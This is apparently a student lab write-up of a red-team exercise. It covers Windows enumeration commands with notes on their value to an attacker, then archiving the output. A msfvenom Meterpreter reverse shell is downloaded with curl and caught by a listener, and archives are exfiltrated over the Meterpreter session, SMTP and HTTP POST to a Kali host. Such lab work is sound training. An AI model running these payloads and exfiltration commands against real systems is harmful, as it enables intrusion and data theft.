- [[Home]]
# Task 1: Enumeration

### Enumeration Commands
| # | Command | Description
-- | -- | --
1 | `whoami /all` | Current user, groups, and privileges
2 | `tasklist /v` | Running processes
3 | `netstat -ano` | Open network sockets and connections
4 | `sc.exe query` | Running services
5 | `net user` | All local user accounts
6 | `net localgroup` | All local groups
7 | `net localgroup Administrators` | Users in the Administrators group
8 | `ipconfig /all` | Network configuration (IP, gateway, DNS)
9 | `netsh advfirewall firewall show rule name=all` | Firewall policies
10 | `arp -a` | ARP table
11 | `net session` | SMB sessions
12 | `systeminfo` | System information

Create a script that redirects all commands to files in `C:\temp`
```
whoami /all > C:\temp\01_groups_and_privileges.txt
tasklist /v > C:\temp\02_running_processes.txt
netstat -ano > C:\temp\03_net_connections.txt
sc query > C:\temp\04_running_services.txt
net user > C:\temp\05_local_users.txt
net localgroup > C:\temp\06_local_groups.txt
net localgroup Administrators > C:\temp\07_admins.txt
ipconfig /all > C:\temp\08_net_configurations.txt
netsh advfirewall firewall show rule name=all > C:\temp\09_firewall_policies.txt
arp -a > C:\temp\10_arp_table.txt
net session > C:\temp\11_smb_sessions.txt
systeminfo > C:\temp\12_system_info.txt
```


`C:\temp` after executing `EnumerationScript.ps1`<br>
<img width="500" height="300" alt="image" src="https://github.com/user-attachments/assets/281387e9-5884-4c63-8459-731673b6263e" /><br>
***

### Command 1: Current user, groups, and privileges
`whoami /all > C:\temp\01_groups_and_privileges.txt`<br>
<img width="450" height="380" alt="image" src="https://github.com/user-attachments/assets/e5fa7cbe-966d-4ce9-bfe4-cc753921cca6" />
<br>

### Command 2: Running processes
`tasklist /v > C:\temp\02_running_processes.txt`<br>
<img width="450" height="380" alt="image" src="https://github.com/user-attachments/assets/a7b56c40-dcfe-48cf-9746-a3720f588c99" />
<br>

### Command 3: Open network sockets and connections
`netstat -ano > C:\temp\03_net_connections.txt`<br>
<img width="450" height="380" alt="image" src="https://github.com/user-attachments/assets/e1c1a651-27ec-4858-a5cc-b5b8b537c88a" />
<br>

### Command 4: Running services
`sc query > C:\temp\04_running_services.txt`<br>
<img width="450" height="380" alt="image" src="https://github.com/user-attachments/assets/0607ae35-cf63-46ea-bde5-7093facf6ea6" />
<br>

### Command 5: All local user accounts
`net user > C:\temp\05_local_users.txt`<br>
<img width="450" height="115" alt="image" src="https://github.com/user-attachments/assets/faded63a-fd01-42f0-92b8-f9f41cd59083" />
<br>

### Command 6: All local groups
`net localgroup > C:\temp\06_local_groups.txt`<br>
<img width="450" height="300" alt="image" src="https://github.com/user-attachments/assets/0975da67-8f1c-4209-9a63-7c27582d2558" />
<br>

### Command 7: Administrators group
`net localgroup Administrators > C:\temp\07_admins.txt`<br>
<img width="450" height="130" alt="image" src="https://github.com/user-attachments/assets/78dd438e-7650-4cb6-8220-881c348c02a3" />
<br>

### Command 8: Network configuration (IP, gateway, DNS)
`ipconfig /all > C:\temp\08_net_configurations.txt`<br>
<img width="450" height="380" alt="image" src="https://github.com/user-attachments/assets/55e3b266-7479-4d52-b141-7cb4205c9e9c" />
<br>

### Command 9: Firewall policies
`netsh advfirewall firewall show rule name=all > C:\temp\09_firewall_policies.txt`<br>
<img width="450" height="380" alt="image" src="https://github.com/user-attachments/assets/58233de1-1503-4fc6-888a-ab04ab254d35" />
<br>

### Command 10: ARP table
`arp -a > C:\temp\10_arp_table.txt`<br>
<img width="450" height="380" alt="image" src="https://github.com/user-attachments/assets/0a75099d-7efd-4770-b879-408a890644dc" />
<br>

### Command 11: SMB sessions
`net session > C:\temp\11_smb_sessions.txt`<br>
<img width="338" height="85" alt="image" src="https://github.com/user-attachments/assets/0a32bdc8-ecc3-4a52-b207-b8c55b1206d3" />
<br>

### Command 12: Systeminformation
`systeminfo > C:\temp\12_system_info.txt`<br>
<img width="450" height="380" alt="image" src="https://github.com/user-attachments/assets/72670078-9039-4f90-8c81-4624ee07e48b" />
<br>

### Additional LOLBins

1. wmic.exe
* **Command:** `wmic qfe list brief`
* **Gathers:** Lists installed Windows updates/patches
* **Attacker value:** Reveals unpatched vulnerabilities. An attacker will cross-references missing KBs against known CVEs to pick a local privilege-escalation exploit that will actually work on this specific host.

2. wmic.exe
* **Command:** `wmic product get name,version`
* **Gathers:** Enumerates installed third-party software and versions.
* **Attacker value:** Identifies vulnerable or misconfigured applications (outdated agents, unpatched software, custom line-of-business apps) that offer an easier foothold than attacking Windows itself, and helps fingerprint the environment.

3. driverquery
* **Command:** driverquery /v /fo list
* **Gathers:** Lists all installed kernel drivers, their versions, and signing status
* **Attacker value:** Outdated or vulnerable drivers are a common vector for kernel-level privilege escalation or EDR/AV bypass. This also indirectly reveals what security tooling is loaded (driver names for EDR/AV kernel components), letting an attacker plan evasion.

4. schtasks
* **Command:** schtasks /query /fo LIST /v
* **Gathers:** Full detail on all scheduled tasks (name, run-as account, trigger, action, last/next run time)
* **Attacker value:** Scheduled tasks often run with elevated or service-account privileges; an attacker looks for a task they can hijack (weak file/permissions on the target executable) for privilege escalation or for a stealthy persistence slot that blends in with legitimate admin activity.

5. net.exe
* **Command:** net view /domain
* **Gathers:** Lists other computers in the domain, and shared resources (SMB shares) on a specific host
* **Attacker value:** Identifies other machines to pivot to and shared folders that may contain credentials, scripts, or sensitive data. Basic lateral movement reconnaissance

## Compressing and archiving
**Prerequisite:** run `mkdir C:\temp\archives`
***

### 7-zip
* **Command:** `"C:\Program Files\7-zip\7z.exe" a -tzip C:\temp\archives\enum_out_7z.zip C:\temp\*.txt`

### tar 
* **Command:** `tar -czvf C:\temp\archives\enum_out.tar.gz -C C:\temp *.txt`

### Compress-Archive
* **Command:** `Compress-Archive -Path C:\temp\*.txt -DestinationPath C:\temp\archives\enum_out_pscompress.zip`

### makecab
**Create a `.ddf` file to compress all the files together instead of doing each one individually:**
```
; enum.ddf
.OPTION EXPLICIT
.Set CabinetNameTemplate=enum_output.cab
.Set DiskDirectoryTemplate=C:\temp\archives
.Set CompressionType=MSZIP
.Set Cabinet=on
.Set MaxDiskSize=0
C:\temp\01_groups_and_privileges.txt
C:\temp\02_running_processes.txt
C:\temp\03_net_connections.txt
C:\temp\04_running_services.txt
C:\temp\05_local_users.txt
C:\temp\06_local_groups.txt
C:\temp\07_admins.txt
C:\temp\08_net_configurations.txt
C:\temp\09_firewall_policies.txt
C:\temp\10_arp_table.txt
C:\temp\11_smb_sessions.txt
C:\temp\12_system_info.txt
```
- Save this file as `enum.ddf`
- run `makecab /f C:\temp\enum.ddf`

### All archives
<img width="500" height="130" alt="image" src="https://github.com/user-attachments/assets/cbd6af17-8d1a-4f30-b488-08802be608b6" />


# Task 2: Exfiltration via C2 Channel
## Part A: Reverse Shell Setup

1. Generate a Meterpreter payload for your Windows VM.
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<KALI_IP> LPORT=5555 -f exe > exfil.exe

# open a channel to curl through
python3 -m http.server 8000
```
Curl on Windows:<br>
```
curl.exe http://10.0.17.39:8000/exfil.exe -o exfil.exe
```

2. Start a listener on your Kali/C2 server:
```
# open msfvenom console with sudo
msfconsole -q

use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 10.0.17.39
set LPORT 5555
set ExitOnSession false
exploit -j
```

3. Run the payload on your Windows VM and verify you get a Meterpreter session
```
.\exfil.exe
```
Enter the new session on Kali<br>
```
sessions -l
sessions -i 1
```

## Part B: File Exfiltration 
1. Use the download command in the session to transfer each archive from C:\temp\ to your c2 server.
```
# double backslashes because meterpreter interprets "\" as an escape character
download -r C:\\temp\\archives /home/kali/Desktop/
```

2. Verify each file transferred completely to your c2.<br>
```
ls -la ~/Desktop/
```
Screenshot of extracted archives:<br>
<img width="355" height="74" alt="{5B7FE46C-D40D-483B-8ED1-6160B94A3ECA}" src="https://github.com/user-attachments/assets/14c73a8c-c17f-49ae-a43b-84152b06b7b3" />

# Task 3: Archive Decompression and Verification
### Prerequisite downloads:
```
sudo apt install p7zip-full -y
sudo apt install cabextract -y
```
### Make destination folders:
```
mkdir -p ~/Desktop/tar_output ~/Desktop/7z_output ~/Desktop/pscompress_output ~/Desktop/cab_output
```

### Decompress archives on Kali:
```
cd ~/Desktop
unzip enum_out_7z.zip -d ~/Desktop/7z_output/
unzip enum_output_pscompress.zip -d ~/Desktop/pscompress_output/
cabextract enum_output.cab -d ~/Desktop/cab_output/
tar -xzvf enum_out.tar.gz -C ~/Desktop/tar_output/
```

### Video showing decompression and intact files:

https://github.com/user-attachments/assets/e086b57d-f137-43eb-98a9-56611279a4f2

# Task 4: Non-Standard Protocol Exfiltration
### To make unzipping the files easier, I wrote a script to unzip all zip files into the desired folders:
* This is not necessary, but I found it useful.
```
#!/bin/bash
unzip enum_out_7z.zip -d /home/champuser/Desktop/7z_output/
unzip enum_output_pscompress.zip -d /home/champuser/Desktop/pscompress_output/
cabextract enum_output.cab -d /home/champuser/Desktop/cab_output/
tar -xzvf enum_out.tar.gz -C /home/champuser/Desktop/tar_output/
```

## SMTP
### Attackers use SMTP as a vehicle to exfiltrate data that has already been collected, or as an initial access vector to drop malware that will later steal files.

Install and start a SMTP server:
```
sudo apt install python3-aiosmtpd -y
```
Write (copy paste) this receiver script:
```
cat > /tmp/extract_smtp.py << 'EOF'
from email import message_from_string
import os
import re

SAVE_DIR = "/home/kali/Desktop/smtp_exfil/"
os.makedirs(SAVE_DIR, exist_ok=True)

# Read the captured SMTP output
with open('/home/kali/Desktop/smtp_capture.txt', 'r') as f:
    content = f.read()

# Extract the email content between DATA markers
match = re.search(r'b\'(.*?)\'', content, re.DOTALL)
if not match:
    # Try finding raw email content directly
    start = content.find('Content-Type:')
    email_content = content[start:]
else:
    email_content = match.group(1)

msg = message_from_string(email_content)
saved = 0
for part in msg.walk():
    if part.get_content_disposition() == 'attachment':
        filename = part.get_filename()
        data = part.get_payload(decode=True)
        filepath = os.path.join(SAVE_DIR, filename)
        with open(filepath, 'wb') as f:
            f.write(data)
        print(f"Saved: {filename} ({len(data)} bytes)")
        saved += 1

print(f"Done. Extracted {saved} attachments.")
EOF
```
Then run
```
python3 /tmp/extract_smtp.py
```

On Windows, send the attachments using Powershell's Send-MailMessage<br>
* You Can run as a one-liner, or you can save it as a `.ps1` file for clarity and reuseability. I did the latter and saved it as `smtp_exfil.ps1`.
```
Send-MailMessage -From "champuser@lab.local" -To "kali@lab.local" -Subject "Exfiltrated Archives" -Body "All files attached" -Attachments "C:\temp\archives\enum_out.tar.gz","C:\temp\archives\enum_out_7z.zip","C:\temp\archives\enum_output_pscompress.zip","C:\temp\archives\enum_output.cab" -SmtpServer 10.0.17.39 -Port 25
```
When you receive the data it will look like this<br>
<img width="340" height="420" alt="image" src="https://github.com/user-attachments/assets/a4faa369-4181-4859-88f7-8bb8598e99ee" />



### Demo Video

## HTTP
### Attackers use POST requests, which are built to send data from a client to a server, to upload large chunks of stolen files or compressed archives to an external C2 server.
* There are a couple different ways to exfiltrate across HTTP, I will be using uploadserver which is python based and requires Windows' Powershell.

**On Kali, download and start uploadserver:**
```
sudo apt update && sudo apt install pipx -y
pipx install uploadserver
cd ~/Desktop
uploadserver 8080
```

**On Windows, POST the files using Powershell:**
```
curl.exe -X POST http://10.0.17.39:8080/upload -F "files=@C:\temp\archives\enum_out.tar.gz"
curl.exe -X POST http://10.0.17.39:8080/upload -F "files=@C:\temp\archives\enum_out_7z.zip"
curl.exe -X POST http://10.0.17.39:8080/upload -F "files=@C:\temp\archives\enum_output_pscompress.zip"
curl.exe -X POST http://10.0.17.39:8080/upload -F "files=@C:\temp\archives\enum_output.cab"
```
**Verify on Kali that the files land in whatever directory you launched uploadserver from (Desktop):**
<img width="500" height="190" alt="image" src="https://github.com/user-attachments/assets/659b0119-23a1-4a59-b07c-0d62c7237f74" />


### Demo Video

https://github.com/user-attachments/assets/a2788bbe-bacd-409f-9698-d40dcc37a96a


